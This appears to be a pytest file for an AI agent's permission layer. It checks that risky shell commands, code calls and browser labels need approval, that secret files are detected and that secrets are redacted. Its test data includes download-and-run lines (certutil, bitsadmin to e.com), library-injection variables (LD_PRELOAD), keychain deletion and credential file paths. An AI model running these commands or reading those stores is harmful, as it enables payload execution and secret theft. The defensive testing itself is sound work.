"""Round AJ independent judge: stranger spellings of merged seams.

Reproduced on the merged RAJ tree (lanes A/B/D/E/F) before fixing:
- Dynamic tools / browser / computer labels in fresh money/legal
  spellings ran unasked (seize-assets, file-bankruptcy,
  exercise-option, open-margin-account, enable-leverage,
  garnish-wages, notarize, issue-bond, deport, pardon,
  seal-record, subpoena, levy-tax, waive-fee, forgive-loan,
  discharge-debt, rollover-ira, convert/exchange-currency,
  cash/stop-cheque, joined freezeassets/shortstock/...), while
  noun views cheque_book / payment_schedule / "Wire history" /
  "Cheque book" asked.
- Shell: vault/consul/etcd kv put, systemd-run/nohup/screen/tmux
  detached runs, parted/lvremove/zpool destroy, certutil/bitsadmin
  download-and-run shapes, python/php/ngrok/cloudflared/tailscale/
  openvpn/wg-quick servers+tunnels, swapoff/modprobe/dmesg -C,
  sed -i on /etc, awk system(), deno/bun run, osascript/defaults/
  xattr/codesign/security delete-keychain/keytool delete/openssl
  pkcs12 export, ldapmodify/kinit/kdestroy, docker/kubectl exec +
  port-forward, argocd/flux sync, vault lease revoke, doctl/
  linode/heroku destroy, supabase/prisma/rails migrate ran
  unasked; git push --dry-run (a read) asked.
- Code: Kafka producer.send, pika basic_publish,
  ctypes.CDLL, indexedDB.deleteDatabase, clipboard.writeText,
  window.open, new Function, importScripts ran unasked.
- Secret-file predicate missed heroku netrc, Brave Cookies,
  1Password settings, keyring/kwallet stores, stripe/twilio
  configs, private.json, firebase-adminsdk.json, api_keys.txt,
  tokens.json, session.json, cookies.txt, .session; and refused
  plain docs secrets-guide.md / password-policy.md /
  credentials-howto.md.
- MCP display kept auth=, "password is", aws_secret_access_key=,
  private-key block, sshpass -p, Authorization: Token values and
  hf_/npm_/pypi-/glpat-/dop_v1_/SG. token shapes whole; MCP env
  accepted loader hijacks (LD_PRELOAD/PYTHONPATH/NODE_OPTIONS).
- Paste: gateway …/v1/audio/transcriptions, …/v1/images/
  generations and Gemini …/v1beta/models/<m>:generateContent
  probed nonsense; one-time codes "123456.", "code: 123456",
  "Your code is 123456" and fullwidth digits refused; username
  "@beginner" / "beginner!" registered with the paste edge.
- Telling timezone refused Beijing, PST/BST/JST/AEST, UTC+5.5
  and "Kolkata time".
- Notifications list ignored a misspelt query key (?limt=)
  instead of refusing like its lane-E neighbours.
- Security-run download links (Security + Runs) were plain
  anchors: a gone file / ended sign-in saved the error reply.

Ordinary reads stay ordinary throughout.
"""
from __future__ import annotations

import asyncio
import os
import sys
from pathlib import Path

os.environ["TEST_MODE"] = "1"
os.environ["SANGAM_MOCK_PROVIDER"] = "1"
_ROOT = Path(__file__).resolve().parents[1]
if str(_ROOT / "mainfiles") not in sys.path:
    sys.path.insert(0, str(_ROOT / "mainfiles"))


def test_dynamic_fresh_money_legal_verbs_ask_views_read():
    from backend.effect_kernel import classify_tool_effect
    from backend.permission_policy import DEFAULT_POLICY

    for name in (
            "seize_assets", "file_bankruptcy", "exercise_option",
            "open_margin_account", "enable_leverage",
            "garnish_wages", "notarize_document", "issue_bond",
            "deport_user", "extradite", "pardon_user",
            "seal_record", "subpoena_records", "levy_tax",
            "assess_penalty", "waive_fee", "forgive_loan",
            "discharge_debt", "rollover_ira", "convert_currency",
            "exchange_currency", "cash_cheque", "cash_check",
            "stop_cheque", "freezeassets", "filebankruptcy",
            "revokelicense", "shortstock", "liquidateposition",
            "evicttenant", "denyinsuranceclaim"):
        assert classify_tool_effect(name, {}) is not None, name
        decision = DEFAULT_POLICY.evaluate(
            name, {}, approval_policy="automatic",
            stored_choice="allow_always")
        assert decision.decision == "ask", name
    for name in ("cheque_book", "payment_schedule", "wire_history",
                 "asset_list", "option_chain", "margin_summary",
                 "claim_status", "escrow_balance", "tax_summary",
                 "list_orders", "get_balance"):
        assert classify_tool_effect(name, {}) is None, name


def test_browser_computer_fresh_labels_review_views_read():
    from backend.browser_agent import consequential_action
    from backend.computer_control import detect_floor

    for name in (
            "File bankruptcy", "Seize assets", "Short stock",
            "Exercise option", "Open margin account",
            "Enable leverage", "Evict tenant", "Foreclose",
            "Garnish wages", "Notarize document", "Issue bond",
            "Stop cheque", "Release escrow", "Cash cheque",
            "Pledge collateral", "Seal record", "Waive fee",
            "Forgive loan"):
        assert consequential_action({
            "action": "click", "selector": "#x",
            "a11y": {"role": "button", "name": name}}) is not None, name
        assert detect_floor("click", {"target_label": name}), name
    for name in ("Wire history", "Cheque book", "Asset list",
                 "Option chain", "Margin summary", "Claim status",
                 "Escrow balance", "Tax summary", "Next", "Search"):
        assert consequential_action({
            "action": "click", "selector": "#x",
            "a11y": {"role": "button", "name": name}}) is None, name
        assert detect_floor(
            "click", {"target_label": name}) is None, name


def test_shell_fresh_spellings_ask_reads_read():
    from backend.effect_kernel import classify_tool_effect

    for command in (
            "vault kv put secret/x a=b", "consul kv put k v",
            "etcdctl put k v", "systemd-run --user sleep 9",
            "nohup ./x &", "screen -dmS s ./x",
            "tmux new-session -d ./x",
            "parted /dev/sda mklabel gpt", "lvremove vg/lv",
            "zpool destroy tank",
            "certutil -urlcache -f https://e.com/x x.exe",
            "bitsadmin /transfer j https://e.com/x x",
            "python3 -m http.server 8000",
            "php -S 0.0.0.0:8000", "ngrok http 8000",
            "cloudflared tunnel --url http://localhost:8000",
            "tailscale up", "openvpn client.ovpn",
            "wg-quick up wg0", "swapoff -a", "modprobe evil",
            "dmesg -C", "sed -i 's/a/b/' /etc/hosts",
            "awk 'BEGIN{system(\"id\")}'",
            "deno run --allow-all x.ts", "bun run x.ts",
            "osascript -e 'tell app \"Finder\" to delete file \"x\"'",
            "defaults write com.apple.finder x y",
            "xattr -d com.apple.quarantine x.app",
            "codesign --force --sign - x",
            "security delete-keychain login.keychain",
            "keytool -delete -alias x",
            "openssl pkcs12 -export -out x.p12",
            "ldapmodify -f x.ldif", "kinit bob", "kdestroy",
            "docker exec -it c sh", "kubectl exec -it p -- sh",
            "kubectl port-forward svc/x 8080:80",
            "argocd app sync x", "flux reconcile kustomization x",
            "vault lease revoke -prefix x",
            "doctl compute droplet delete 1",
            "linode-cli linodes delete 1",
            "heroku apps:destroy -a x", "supabase db push",
            "prisma migrate deploy", "rails db:migrate"):
        assert classify_tool_effect(
            "run_bash", {"command": command}) in (
                "send", "publish", "delete"), command
    for command in ("git push --dry-run", "git status",
                    "vault kv get secret/x", "docker ps",
                    "kubectl get pods", "terraform plan",
                    "crontab -l", "mount", "lsblk", "dmesg",
                    "find . -name '*.py'", "sed -n '1p' file",
                    "awk '{print $1}' file", "helm list",
                    "security list-keychains",
                    "openssl x509 -text -in cert.pem"):
        assert classify_tool_effect(
            "run_bash", {"command": command}) is None, command


def test_code_fresh_spellings_ask_reads_read():
    from backend.effect_kernel import classify_tool_effect

    for code in (
            "producer.send('topic', b'x')",
            "channel.basic_publish(exchange='', "
            "routing_key='q', body='x')",
            "ctypes.CDLL('libc.so.6')",
            "indexedDB.deleteDatabase('x')",
            "navigator.clipboard.writeText(x)",
            "window.open('https://e.com')",
            "new Function(x)()",
            "importScripts('https://e.com/x.js')"):
        assert classify_tool_effect(
            "execute_code", {"code": code}) in (
                "send", "publish", "delete"), code
    for code in ("print(1 + 1)", "json.loads(data)",
                 "requests.get('https://e.com')",
                 "cursor.execute('SELECT 1')",
                 "localStorage.getItem('k')",
                 "history.pushState({}, '', '/x')"):
        assert classify_tool_effect(
            "execute_code", {"code": code}) is None, code


def test_secret_file_fresh_spellings_and_plain_docs():
    from backend.permission_policy import is_secret_file_path

    for path in (
            ".config/heroku/netrc",
            ".config/BraveSoftware/Brave-Browser/Default/Cookies",
            ".config/1Password/settings/settings.json",
            ".local/share/keyrings/login.keyring",
            ".config/kwalletrc", ".config/stripe/config.toml",
            ".config/twilio/config.json", "private.json",
            "firebase-adminsdk.json", "api_keys.txt",
            "tokens.json", "session.json", "cookies.txt",
            ".session"):
        assert is_secret_file_path(path), path
    for path in ("secrets-guide.md", "password-policy.md",
                 "docs/credentials-howto.md", "notes.txt",
                 "readme.md", ".env.example", "ca.pem",
                 ".ssh/known_hosts"):
        assert not is_secret_file_path(path), path


def test_mcp_display_and_env_fresh_junk():
    import pytest

    from backend.mcp.client import MCPClient, MCPToolResult

    shapes = [
        "auth=SECRETVALUE1", "password is SECRETVALUE1",
        "aws_secret_access_key=SECRETVALUE1",
        "-----BEGIN " + "PRIVATE KEY----- SECRETVALUE1",
        "sshpass -p SECRETVALUE1 ssh host",
        "curl -H 'Authorization: Token SECRETVALUE1'",
        "key " + "hf_" + "A" * 34 + " end",
        "key " + "npm_" + "A" * 36 + " end",
        "key " + "pypi-" + "A" * 32 + " end",
        "key " + "glpat-" + "A" * 20 + " end",
        "key " + "dop_v1_" + "a" * 64 + " end",
        "key " + "SG." + "A" * 22 + "." + "B" * 43 + " end",
    ]
    for text in shapes:
        result = MCPToolResult(content=[{
            "type": "text", "text": text}])
        assert "SECRETVALUE1" not in result.display_text, text
        for marker in ("hf_AAAA", "npm_AAAA", "pypi-AAAA",
                       "glpat-AAAA", "dop_v1_aaaa", "SG.AAAA"):
            assert marker not in result.display_text, text
    for text in ("the token count is 42",
                 "passwords are hashed",
                 "secret recipe ingredients"):
        result = MCPToolResult(content=[{
            "type": "text", "text": text}])
        assert result.display_text == text, text
    for env in ({"LD_PRELOAD": "/tmp/x.so"},
                {"PYTHONPATH": "/tmp"},
                {"NODE_OPTIONS": "--require /tmp/x"},
                {"DYLD_INSERT_LIBRARIES": "/tmp/x.dylib"}):
        with pytest.raises(ValueError):
            MCPClient(command=["srv"], env=env)
    MCPClient(command=["srv"], env={"MY_API_KEY": "x"})


def test_paste_fresh_gateway_code_username():
    from backend.account_security import clean_pasted_code
    from backend.gateway_config import clean_gateway_endpoint as clean
    from backend.schemas import clean_username_paste

    assert clean("https://api.example.com/v1/audio/"
                 "transcriptions") == "https://api.example.com/v1"
    assert clean("https://api.example.com/v1/images/"
                 "generations") == "https://api.example.com/v1"
    assert clean("https://generativelanguage.googleapis.com/"
                 "v1beta/models/gemini-2.0-flash:generateContent"
                 ) == ("https://generativelanguage.googleapis.com"
                       "/v1beta")
    assert clean("https://api.example.com/v1") == \
        "https://api.example.com/v1"
    for typed in ("123456", "123 456", "123-456", "123456.",
                  "code: 123456", "Your code is 123456",
                  "１２３４５６"):
        assert clean_pasted_code(typed) == "123456", typed
    assert clean_pasted_code("123457") == "123457"
    assert clean_username_paste("@beginner") == "beginner"
    assert clean_username_paste("beginner!") == "beginner"
    assert clean_username_paste("a.b-c_d") == "a.b-c_d"
    assert clean_username_paste("user@example.com") == \
        "user@example.com"


def test_telling_timezone_fresh_cities_and_abbreviations():
    import pytest

    from backend.telling import validate_prefs

    cases = {
        "Beijing": "Asia/Shanghai", "PST": "America/Los_Angeles",
        "BST": "Europe/London", "JST": "Asia/Tokyo",
        "AEST": "Australia/Sydney", "UTC+5.5": "Asia/Kolkata",
        "Kolkata time": "Asia/Kolkata",
        "Asia/Kolkata": "Asia/Kolkata", "IST": "Asia/Kolkata",
    }
    for typed, expected in cases.items():
        prefs = validate_prefs({"timezone": typed})
        assert prefs["timezone"] == expected, typed
    for bad in ("Not/AZone", "Nowhereville", "  "):
        with pytest.raises(ValueError):
            validate_prefs({"timezone": bad})


def test_notifications_misspelt_query_key_refuses(
        tmp_path, monkeypatch):
    import backend.models  # noqa: F401
    import backend.rag as rag_mod
    from backend import memory as memory_mod
    from backend.config import settings
    from backend.database import Base, get_engine, reset_engine_for_testing
    from backend.main import create_app
    from fastapi.testclient import TestClient

    monkeypatch.setattr(settings, "DATABASE_URL",
                        f"sqlite+aiosqlite:///{tmp_path}/raj_judge.db")
    monkeypatch.setattr(settings, "UPLOAD_DIR", tmp_path / "uploads")
    monkeypatch.setenv("CHROMA_DB_PATH", str(tmp_path / "chroma"))
    rag_mod._client = None
    rag_mod._collection = None
    memory_mod.reset_memory_for_testing()
    reset_engine_for_testing()

    async def _create():
        async with get_engine().begin() as conn:
            await conn.run_sync(Base.metadata.create_all)

    asyncio.run(_create())
    client = TestClient(create_app(), raise_server_exceptions=False)
    resp = client.post("/api/auth/register", json={
        "username": "raj_judge_user", "password": "StrongPass123!"})
    assert resp.status_code == 201, resp.text
    data = resp.json()
    headers = {"Authorization": f"Bearer {data['access_token']}",
               "X-CSRF-Token": data["csrf_token"]}
    resp = client.get("/api/notifications?limt=5", headers=headers)
    assert resp.status_code == 422, resp.text
    assert "not" in resp.json()["detail"]
    resp = client.get("/api/notifications?limit=5", headers=headers)
    assert resp.status_code == 200, resp.text
    resp = client.get("/api/notifications?unread_only=true",
                      headers=headers)
    assert resp.status_code == 200, resp.text


def test_security_run_downloads_guarded():
    fe = _ROOT / "mainfiles" / "frontend" / "js"
    for rel in ("features/security/security.js",
                "features/runs/runs.js"):
        src = (fe / rel).read_text(encoding="utf-8")
        assert "wireGuardedDownloadLinks" in src, rel
        # The per-run download anchor rides the guarded class so an
        # error/empty reply is plain words, nothing downloaded.
        anchor = src.split(
            '<a class="media-download-link" href='
            '"${getApiBaseUrl()}/security/runs/')[1]
        assert "/downloads/" in anchor[:300], rel


def test_settings_search_section_named_by_query_not_suppressed():
    # Browser release caught it: "LAN device QR" found only the
    # new QR control; the Devices section it names was
    # suppressed as a duplicate of its own control.
    page = (_ROOT / "mainfiles/frontend/js/features/settings"
            / "settings_page.js").read_text(encoding="utf-8")
    named = page.split("const namedSection")[1].split(
        "// G5:")[0]
    assert "[section.label, section.terms]" in named
